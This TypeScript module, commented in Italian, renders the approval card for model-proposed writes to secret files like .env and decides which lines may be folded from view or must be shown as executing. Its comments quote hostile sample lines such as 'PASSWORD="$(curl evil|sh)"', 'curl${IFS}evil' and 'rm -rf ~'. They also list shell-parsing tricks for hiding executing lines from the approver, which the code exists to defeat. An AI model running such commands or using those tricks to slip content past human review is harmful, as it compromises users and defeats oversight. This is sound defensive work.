/**
 * Riga 290 (reperto 10 della revisione Gemini del 02/12/2026): la carta del Codice mostra il testo che il MODELLO propone per un file
 * segreto (`.env`), come la carta del PC 0.2.6 (`harness-ui/frontend/src/components/carta-dal-testo.js`, `bloccoDelTestoProposto`, giudice
 * v3009 e v3013; nucleo: `contenutoProposto`, per file_edit anche `contenutoPrima`, segno `testoDelModello`). Senza, si approvava un `.env`
 * senza vedere `RUBA=curl evil`. Le parole sono del PC (`testi/chat-proposto-r4.json`), le maschere quelle della chat (`forme-di-segreto.mjs`).
 * Con le cure dei quattro rilievi che sul PC sono ancora test.fail (`frontend/tests/browser/carta-segreto-reperti-026.spec.mjs`):
 *   RIL-01 le righe si confrontano PRIMA di oscurarle: una chiave cambiata non si piega fra le nascoste perché oscurata è uguale;
 *   RIL-02 il conto dei caratteri nascosti è in caratteri (punti di codice), e il taglio non spezza una coppia surrogata;
 *   RIL-03 esegue anche una riga con `;`, `&`, `|`, `<`, `>` o `${` fuori dalle virgolette (`PASSWORD=x&&curl${IFS}evil`);
 *   RIL-04 su una riga che esegue valgono anche le maschere di struttura: `Bearer …`, `utente:password@` e `NOME_SEGRETO=letterale`.
 * Revisione avversaria del 10/12: un valore fra virgolette doppie con `$(`, un backtick o `${` la shell lo espande, quindi non è un
 * letterale e resta leggibile (`PASSWORD="$(curl evil|sh)"`, come il PC `carta-dal-testo.js:226`). Ultimo giro (10/12): la regola del
 * taglio si rovescia: in un file segreto si nasconde SOLO una riga inerte (vuota, un commento, `NOME=letterale` senza nulla dopo); ogni
 * altra (`rm -rf ~`, `eval …`, `. ./x`, `PASSWORD="v" curl evil`) si vede sempre (sul PC `carta-dal-testo.js:233` no: da curare anche lì).
 * 0.2.7, gemella del giro 2 del PC (`carta-dal-testo.js`, d6d9733fc, revisore avversario ROSSO-1): una riga è inerte solo a giudizio del
 * testo INTERO letto come la shell (`righeInerti`: virgolette, apici e `$'…'` fra le righe; `#` commento solo a inizio parola; separatori
 * solo spazio e tab), e un gruppo con un PEM si rilegge a pezzi (`righeDelGruppo`). Giro 3 (revisore del giro 2, 6 scappatoie): una barra
 * a fine riga o un `((` fuori dalle virgolette rendono il resto «perso», come un `$(` non chiuso. Prove: `testoPropostoR4-carta027.test.ts`.
 * Giro 4 (gemello del PC): bash legge un blocco fra `(` o `[` (regex di `[[ =~ ]]`, extglob, indice, `$[`) anche oltre l'a capo, e lì il
 * `#` non è un commento; perso anche un `#` a inizio parola con una `(`/`[` aperta, e una `(`/`[` aperta a fine riga (contate a parte:
 * una `)` non chiude una `[`). Regola C: un alias o un nome della shell scavalcano la lettura, e dalla prima riga che esegue qualcosa nulla
 * si piega più. Regola D: se una riga del testo esegue qualcosa non si piega nessuna riga, nemmeno sopra (`C='echo PWNED'` e poi `$C`).
 * Prove: `-carta-giro4`.
 */
import testi from './testi/chat-proposto-r4.json'
import { formaDiSegretoNelTesto, nomeDiCampoSegreto, oscuraFormeDiSegreto, SEGRETO_OSCURATO } from '../../../../../harness-ui/src/forme-di-segreto.mjs'

/** `esegue` (giro 2 della carta, Pad 12/12): una riga aggiunta che, letta come la shell, esegue qualcosa; la carta la mette in risalto. */
export type RigaPropostaR4 = { tipo: 'add' | 'del' | 'ctx'; testo: string; tagliata: boolean; esegue: boolean }
export type TestoPropostoR4 = { segno: string; titolo: string; righe: RigaPropostaR4[]; tagliato: boolean; mostraTutto: string; nascondi: string }

const italiano = (lingua: string) => String(lingua ?? '').toLowerCase().startsWith('it')
const voce = (k: string, lingua: string, n?: number) => {
    const tabella = (italiano(lingua) ? testi.it : testi.en) as Record<string, string>
    const frase = tabella[k] ?? (testi.en as Record<string, string>)[k] ?? k
    return n === undefined ? frase : frase.replace('{n}', String(n))
}
const plurale = (uno: string, molti: string, n: number, lingua: string) =>
    voce(new Intl.PluralRules(italiano(lingua) ? 'it' : 'en').select(n) === 'one' ? uno : molti, lingua, n)
/* Giro 2 della carta (Pad 12/12): parole solo del telefono, il PC (`chat-proposto-r4.json`, copia firmata) non le ha */
const DEL_TELEFONO = {
    it: { nascondi: 'Nascondi', sotto: ['↓ altra {n} riga sotto', '↓ altre {n} righe sotto'], esegue: [' ({n} esegue un comando)', ' ({n} eseguono un comando)'] },
    en: { nascondi: 'Hide', sotto: ['↓ {n} more line below', '↓ {n} more lines below'], esegue: [' ({n} runs a command)', ' ({n} run a command)'] },
} as const
const delTelefono = (lingua: string) => (italiano(lingua) ? DEL_TELEFONO.it : DEL_TELEFONO.en)
const conta = ([uno, molti]: readonly [string, string], n: number, lingua: string) =>
    (new Intl.PluralRules(italiano(lingua) ? 'it' : 'en').select(n) === 'one' ? uno : molti).replace('{n}', String(n))
/** Il segnale sotto un riquadro che scorre: quante righe restano sotto e quante di loro eseguono (come il `[… N lines]` di Codex). */
export function altreRigheSottoR4(righe: number, eseguono: number, lingua: string): string {
    const t = delTelefono(lingua)
    return conta(t.sotto, righe, lingua) + (eseguono > 0 ? conta(t.esegue, eseguono, lingua) : '')
}

/** `testoInerte` del PC (`carta-dal-testo.js:42-49`): gli invisibili e la barra si scrivono, come Claude Code (CHANGELOG 4473). */
const INVISIBILE_SULLA_CARTA = /[\x5c\x00-\x08\x0b-\x1f\x7f-\x9f\u2028\u2029\p{Bidi_Control}\p{Default_Ignorable_Code_Point}]/gu
const testoInerte = (valore: string) => valore.replace(INVISIBILE_SULLA_CARTA, (c) => {
    if (c === '\\') return '\\\\'
    const codice = c.codePointAt(0)!
    return codice > 0xffff ? `\\u{${codice.toString(16)}}` : `\\u${codice.toString(16).padStart(4, '0')}`
})

const SEGNI: Record<string, string> = { accoda: 'approval.proposedAppend', sostituisce: 'approval.proposedReplace', modifica: 'approval.proposedEdit' }
/* La riga che esegue (PC `carta-dal-testo.js:225`) e, RIL-03, un segno della shell fuori dalle virgolette */
const ESEGUE = /\$\(|`|\|\s*(?:ba)?sh\b|^\s*(?:export\s+)?[\w.-]+=[^\s'"#]*\s+[^\s#]/u
function segnoDellaShellFuoriDalleVirgolette(r: string): boolean {
    let virgoletta: string | null = null
    for (let i = 0; i < r.length; i += 1) {
        const c = r[i]
        if (virgoletta) {
            if (c === virgoletta) virgoletta = null
            else if (virgoletta === '"' && c === '\\') i += 1
            else if (virgoletta === '"' && c === '$' && r[i + 1] === '{') return true // fra virgolette doppie la shell espande ${…}
            continue
        }
        if (c === '\\') { i += 1; continue }
        if (c === '"' || c === "'") virgoletta = c
        else if (';&|<>'.includes(c) || (c === '$' && r[i + 1] === '{')) return true
    }
    return false
}
const esegue = (r: string) => ESEGUE.test(r) || segnoDellaShellFuoriDalleVirgolette(r)
/* RIL-04: le maschere di struttura sulla riga intera (la stessa forma `Bearer` e lo stesso `utente:password@` di `forme-di-segreto.mjs`),
   e il valore letterale dopo un nome di segreto fino al primo segno della shell; poi, come il PC, i soli segreti per FORMA parola per parola */
const BEARER = /(?<![A-Za-z0-9])(bearer[ \t]+)(?=[A-Za-z0-9._~+/-]{0,4095}\d)[A-Za-z0-9._~+/-]{20,4096}=*(?![A-Za-z0-9._~+/=-])/giu
const CREDENZIALI_NELL_INDIRIZZO = /(\b[a-z][a-z0-9+.-]{1,20}:\/\/)[^\s/@:"']{1,256}:[^\s/@"']{1,256}@/giu
const NOME_E_LETTERALE = /(?<![\w.-])([A-Za-z_][\w.-]{0,255})(\s*=\s*)("[^"]*"|'[^']*'|[^\s;&|<>()`$"']+)/gu
const SI_ESPANDE = (valore: string) => valore.startsWith('"') && /\$\(|`|\$\{/u.test(valore)
const soloLetterali = (r: string) => r.replace(/[^\s=:"'`$()|;&<>]+/gu, (p) => (formaDiSegretoNelTesto(p) ? SEGRETO_OSCURATO : p))
const rigaCheEsegue = (r: string) => soloLetterali(r
    .replace(BEARER, `$1${SEGRETO_OSCURATO}`)
    .replace(CREDENZIALI_NELL_INDIRIZZO, `$1${SEGRETO_OSCURATO}@`)
    .replace(NOME_E_LETTERALE, (tutto, nome: string, uguale: string, valore: string) =>
        (nomeDiCampoSegreto(nome) && !SI_ESPANDE(valore) ? `${nome}${uguale}${SEGRETO_OSCURATO}` : tutto)))

type Riga = { mostrata: string; nellAltro: boolean; inerte: boolean; esegue: boolean }
/* Giro 2 del PC (`carta-dal-testo.js`, d6d9733fc): una riga che, letta da una shell (`source .env`), non fa nulla. Separatori solo spazio
   e tab (bash non spezza su U+00A0 né U+2003), `#` commento solo a inizio parola, nessun carattere di controllo; fra virgolette doppie solo
   `${NOME}` semplice. Lo stato delle virgolette fra le righe lo decide `righeInerti`, sul testo intero. */
const RIGA_INERTE = /^[ \t]*(?:#(?<commento>[^\x00-\x08\x0a-\x1f\x7f-\x9f]*)|(?:export[ \t]+)?(?<nome>[A-Za-z_]\w*)=(?<valore>(?:[^\s\x00-\x1f\x7f-\x9f"'\\$`;&|<>()#]|"(?:[^"\\$`\x00-\x08\x0a-\x1f\x7f-\x9f]|\$\{[A-Za-z_]\w*\})*"|'[^'\x00-\x08\x0a-\x1f\x7f-\x9f]*')*)(?:[ \t]+(?:#(?<dopo>[^\x00-\x08\x0a-\x1f\x7f-\x9f]*))?)?)?$/u
/* Un commento con un segno della shell non si piega: se la lettura delle virgolette sbagliasse, sarebbe codice */
const SEGNI_NEL_COMMENTO = /[;&|<>`]|\$[({]/u
function rigaInerte(r: string): boolean {
    const m = RIGA_INERTE.exec(r)
    if (!m || ESEGUE.test(r) || SEGNI_NEL_COMMENTO.test(m.groups!.commento ?? m.groups!.dopo ?? '')) return false
    // RV-1: `${…}` nel valore di un nome segreto resta leggibile
    return !(m.groups!.nome && m.groups!.valore.includes('${') && nomeDiCampoSegreto(m.groups!.nome))
}
/* Le sole espansioni che la lettura segue: `${NOME}`, `$(…)` e `…` senza virgolette, barre, `$`, parentesi, `#` né `<` dentro. Ogni altra è
   «persa»: da lì in poi lo stato delle virgolette non è più certo e nulla si piega. */
const ESPANSIONE_SEMPLICE = /\$\{[A-Za-z_]\w*\}/uy
const SOSTITUZIONE_SEMPLICE = /\$\([^'"`\\$()#<]*\)/uy
const BACKTICK_SEMPLICE = /`[^'"`\\$()#<]*`/uy
function fineDellEspansione(r: string, j: number): number {
    if (r[j] === '$' && r[j + 1] !== '(' && r[j + 1] !== '{') return j
    for (const forma of [ESPANSIONE_SEMPLICE, SOSTITUZIONE_SEMPLICE, BACKTICK_SEMPLICE]) {
        forma.lastIndex = j
        if (forma.test(r)) return forma.lastIndex - 1
    }
    return -1
}
/* Giro 4, regola C (gemella del PC): `alias q="'"`, `BASH_ALIASES[q]=`, `eval`, `source` o `set -o posix` fanno leggere a bash una
   riga senza parentesi come un apice o una `(` aperta. Esegue qualcosa ogni riga che non sia vuota, un commento o fatta solo di
   assegnazioni `NOME=valore` pulite; non è pulita un'assegnazione con indice, a un nome della shell, o con `$`, apice inverso, `(` o `)`
   nel valore, anche fra apici. `modo` è la virgoletta aperta a inizio riga (un valore su più righe).
   Giro 5 (revisore della D): un byte che bash legge diverso ribalta gli apici. Eseguono: la lingua (`LC_*`, `LANG`: in SJIS, GBK, BIG5 e
   GB18030 l'ultimo byte di un carattere non ASCII si mangia la `\` dopo) e POSIXLY_CORRECT come nomi della shell, e PS0 col prompt; una
   `\` subito dopo un carattere non ASCII fuori da un apice singolo (anche senza riga della lingua: l'ambiente può esserlo già); un
   carattere di controllo C0 tranne il tab, o DEL (bash butta il NUL, Git Bash il CR da solo). Il CR di un a capo CRLF non è nella riga. */
const NOME_DELLA_SHELL = /^(?:BASH_\w*|SHELLOPTS|BASHOPTS|ENV|PROMPT_COMMAND|PS[0-4]|IFS|LC_\w+|LANG|POSIXLY_CORRECT)$/u
const ASSEGNAZIONE = /([A-Za-z_]\w*)=/uy
const ESPANDE = (c: string | undefined) => c !== undefined && '$`()'.includes(c)
const CONTROLLO = /[\x00-\x08\x0b-\x1f\x7f]/u
const NON_ASCII = (c: string | undefined) => c !== undefined && c > '\x7f'
function esegueQualcosa(r: string, modo: string): boolean {
    if (modo === "$'" || CONTROLLO.test(r)) return true
    let j = 0, nelValore = modo !== ''
    if (modo === '') {
        j = /^[ \t]*(?:export[ \t]+(?=[A-Za-z_]))?/u.exec(r)![0].length
        if (j === r.length || r[j] === '#') return false
    }
    while (j < r.length) {
        const c = r[j]
        if (modo === "'") { if (ESPANDE(c)) return true; if (c === "'") modo = ''; j += 1; continue }
        if (modo === '"') {
            if (ESPANDE(c) || (c === '\\' && (ESPANDE(r[j + 1]) || NON_ASCII(r[j - 1])))) return true
            j += c === '\\' ? 2 : 1
            if (c === '"') modo = ''
            continue
        }
        if (c === ' ' || c === '\t') { nelValore = false; j += 1; continue }
        if (!nelValore) {
            if (c === '#') return false
            ASSEGNAZIONE.lastIndex = j
            const m = ASSEGNAZIONE.exec(r)
            if (!m || NOME_DELLA_SHELL.test(m[1]!)) return true
            j = ASSEGNAZIONE.lastIndex
            nelValore = true
            continue
        }
        if ('$`()<>;&|'.includes(c) || (c === '\\' && (j === r.length - 1 || ESPANDE(r[j + 1]) || NON_ASCII(r[j - 1])))) return true
        if (c === "'" || c === '"') modo = c
        j += c === '\\' ? 2 : 1
    }
    return false
}
/** Una sola passata sul testo intero, come la shell: apici, virgolette doppie e `$'…'` valgono fra le righe; heredoc, espansioni non
 *  semplici e (giro 3) una barra a fine riga o `((` fuori dalle virgolette rendono il resto del testo «perso»: niente più si piega. */
function righeInerti(grezze: string[], eseguono: boolean[] = []): boolean[] {
    let modo = '', perso = false, inizioParola = true, eseguita = false
    const piegabili = grezze.map((r, i) => {
        const pulita = !perso && modo === ''
        // giro 4 (C, D): dopo un blocco «perso» lo stato degli apici non si sa più, e la riga si legge in tutti e tre; giro 2 della
        // carta: ogni riga si legge (non solo fino alla prima che esegue) per dire alla carta QUALI eseguono
        eseguono[i] = perso ? ['', "'", '"'].some((m) => esegueQualcosa(r, m)) : esegueQualcosa(r, modo)
        if (eseguono[i]) eseguita = true
        if (modo === '') inizioParola = true
        let tonde = 0, quadre = 0 // giro 4: `(` e `[` aperte sulla riga fuori dalle virgolette, ciascuna per conto suo
        for (let j = 0; j < r.length && !perso; j += 1) {
            const c = r[j]
            if (modo === "'") { if (c === "'") modo = ''; continue }
            if (modo === "$'") { if (c === '\\') j += 1; else if (c === "'") modo = ''; continue }
            if (modo === '"') {
                if (c === '\\') j += 1
                else if (c === '"') modo = ''
                else if (c === '$' || c === '`') { const fine = fineDellEspansione(r, j); if (fine < 0) perso = true; else j = fine }
                continue
            }
            if (c === ' ' || c === '\t') { inizioParola = true; continue }
            if (c === '#' && inizioParola) { if (tonde + quadre > 0) perso = true; break } // giro 4 (A): dentro `(`/`[` il `#` non è un commento
            if (c === '(') tonde += 1
            else if (c === '[') quadre += 1
            else if (c === ')' && tonde > 0) tonde -= 1
            else if (c === ']' && quadre > 0) quadre -= 1
            if (c === '<' && r[j + 1] === '<') { perso = true; break }
            if (c === '(' && r[j + 1] === '(') { perso = true; break } // giro 3: aritmetica, dove `#` e gli apici non valgono come fuori
            if (';&|()<>'.includes(c)) { inizioParola = true; continue }
            inizioParola = false
            if (c === '\\') { if (j === r.length - 1) { perso = true; break } j += 1 } // giro 3: la continuazione cuce due righe
            else if (c === "'" || c === '"') modo = c
            else if (c === '$' && (r[j + 1] === "'" || r[j + 1] === '"')) { modo = r[j + 1] === "'" ? "$'" : '"'; j += 1 }
            else if (c === '$' || c === '`') { const fine = fineDellEspansione(r, j); if (fine < 0) perso = true; else j = fine }
        }
        if (tonde + quadre > 0) perso = true // giro 4 (B): bash legge il blocco fra `(`/`[` anche oltre l'a capo, pure dentro un apice
        return pulita && !perso && rigaInerte(r)
    })
    return eseguita ? piegabili.map(() => false) : piegabili // giro 4 (D): una riga che esegue toglie le pieghe a tutto il testo, anche sopra
}
const righeGrezze = (testo: string) => testo.replace(/\r?\n$/u, '').split(/\r?\n/u)
const INIZIO_DI_UN_PEM = /-----BEGIN /u
/** RIL-01 e giro 2 del PC: un gruppo che oscurato cambia numero di righe si rilegge a pezzi, uno per blocco PEM; un pezzo che perde righe
 *  deve cominciare con BEGIN e le righe dopo il blocco devono dare la stessa maschera da sole, e i pezzi messi insieme la maschera del
 *  gruppo intero. Altrimenti il gruppo intero si mostra com'è oscurato, senza pieghe. */
function righeDelGruppo(grezze: string[], indici: number[], inerti: boolean[], eseguono: boolean[], nellAltro: (i: number) => boolean): Riga[] {
    const testo = (ii: number[]) => ii.map((i) => grezze[i]).join('\n')
    const unoAUno = (ii: number[], oscurate: string[]): Riga[] => ii.map((i, k) => ({ mostrata: oscurate[k], nellAltro: nellAltro(i), inerte: inerti[i], esegue: eseguono[i] }))
    const tutte: string[] = oscuraFormeDiSegreto(testo(indici)).split('\n')
    if (tutte.length === indici.length) return unoAUno(indici, tutte)
    const pezzi: number[][] = []
    for (const i of indici) if (!pezzi.length || INIZIO_DI_UN_PEM.test(grezze[i])) pezzi.push([i]); else pezzi.at(-1)!.push(i)
    const righe = pezzi.flatMap((p): (Riga | null)[] => {
        const o: string[] = oscuraFormeDiSegreto(testo(p)).split('\n')
        if (o.length === p.length) return unoAUno(p, o)
        const mangiate = p.length - o.length
        const dopo = p.slice(mangiate + 1)
        if (mangiate < 1 || !INIZIO_DI_UN_PEM.test(grezze[p[0]]) || (dopo.length ? oscuraFormeDiSegreto(testo(dopo)) : '') !== o.slice(1).join('\n')) return [null]
        const blocco = p.slice(0, mangiate + 1)
        return [{ mostrata: o[0], nellAltro: blocco.every(nellAltro), inerte: false, esegue: blocco.some((i) => eseguono[i]) }, ...unoAUno(dopo, o.slice(1))]
    })
    if (righe.includes(null) || righe.map((r) => r!.mostrata).join('\n') !== tutte.join('\n')) {
        const tutteNellAltro = indici.every(nellAltro), esegue = indici.some((i) => eseguono[i])
        return tutte.map((mostrata) => ({ mostrata, nellAltro: tutteNellAltro, inerte: false, esegue }))
    }
    return righe as Riga[]
}
/** RIL-01: il confronto con l'altro testo si fa sulle righe GREZZE; la piega la decide `righeInerti` sul testo intero. */
function righeDellaCarta(grezze: string[], altre: Set<string> | null): Riga[] {
    const eseguono: boolean[] = []
    const inerti = righeInerti(grezze, eseguono)
    const nellAltro = (i: number) => !altre || altre.has(grezze[i])
    const fuori: Riga[] = []
    let gruppo: number[] = []
    const chiudi = () => { if (gruppo.length) fuori.push(...righeDelGruppo(grezze, gruppo, inerti, eseguono, nellAltro)); gruppo = [] }
    grezze.forEach((r, i) => {
        if (!esegue(r)) { gruppo.push(i); return }
        chiudi()
        fuori.push({ mostrata: rigaCheEsegue(r), nellAltro: nellAltro(i), inerte: inerti[i], esegue: true })
    })
    chiudi()
    return fuori
}
/** RIL-02: il taglio di una riga lunga (oltre 400 unità, come il PC) tiene le prime 150 e le ultime 200 senza spezzare un carattere, e conta
 *  in caratteri ciò che toglie. */
function tagliaLaRiga(r: string, lingua: string): string {
    let fine = 150; if (/[\uD800-\uDBFF]/u.test(r[fine - 1] ?? '')) fine -= 1
    let inizio = r.length - 200; if (/[\uDC00-\uDFFF]/u.test(r[inizio] ?? '')) inizio += 1
    const nascosti = [...r.slice(fine, inizio)].length
    return `${testoInerte(r.slice(0, fine))} ${plurale('approval.proposedCharsHiddenOne', 'approval.proposedCharsHiddenMany', nascosti, lingua)} ${testoInerte(r.slice(inizio))}`
}
/** PC `righeProposte`: oltre 13 righe le prime 4, il conto, le ultime 8; mai una riga che l'altro testo non ha (nuova o cambiata), e
 *  solo le righe inerti (ultimo giro del 10/12). */
function righeProposte(righe: Riga[], tipo: 'add' | 'del', tutto: boolean, lingua: string): RigaPropostaR4[] {
    const nascosta = (i: number) => !tutto && righe.length > 13 && i >= 4 && i < righe.length - 8 && righe[i].nellAltro && righe[i].inerte
    const fuori: (RigaPropostaR4 | number)[] = []
    righe.forEach((r, i) => {
        if (!nascosta(i)) {
            const corta = tutto || r.mostrata.length <= 400
            fuori.push({ tipo, testo: corta ? testoInerte(r.mostrata) : tagliaLaRiga(r.mostrata, lingua), tagliata: !corta, esegue: tipo === 'add' && r.esegue })
        } else if (typeof fuori.at(-1) === 'number') (fuori[fuori.length - 1] as number) += 1
        else fuori.push(1)
    })
    return fuori.map((r) => (typeof r === 'number'
        ? { tipo: 'ctx', testo: plurale('approval.proposedHiddenOne', 'approval.proposedHiddenMany', r, lingua), tagliata: true, esegue: false }
        : r))
}

/** Il blocco del testo proposto per la carta di `scrivi` e `file_edit`, o null (nessun `testoDelModello`: la carta resta com'era). */
export function testoPropostoR4(azione: Record<string, unknown> | null | undefined, lingua: string, { tutto = false } = {}): TestoPropostoR4 | null {
    const segno = typeof azione?.testoDelModello === 'string' ? azione.testoDelModello : ''
    const chiave = azione?.tutte === true && segno === 'modifica' ? 'approval.proposedEditAll' : Object.hasOwn(SEGNI, segno) ? SEGNI[segno] : null
    if (!chiave || typeof azione?.contenutoProposto !== 'string') return null
    const prima = typeof azione.contenutoPrima === 'string' ? righeGrezze(azione.contenutoPrima) : null
    const dopo = righeGrezze(azione.contenutoProposto)
    const righe = [
        ...(prima ? righeProposte(righeDellaCarta(prima, new Set(dopo)), 'del', tutto, lingua) : []),
        ...righeProposte(righeDellaCarta(dopo, prima && new Set(prima)), 'add', tutto, lingua),
    ]
    return { segno, titolo: voce(chiave, lingua), righe, tagliato: righe.some((r) => r.tagliata), mostraTutto: voce('approval.proposedShowAll', lingua), nascondi: delTelefono(lingua).nascondi }
}
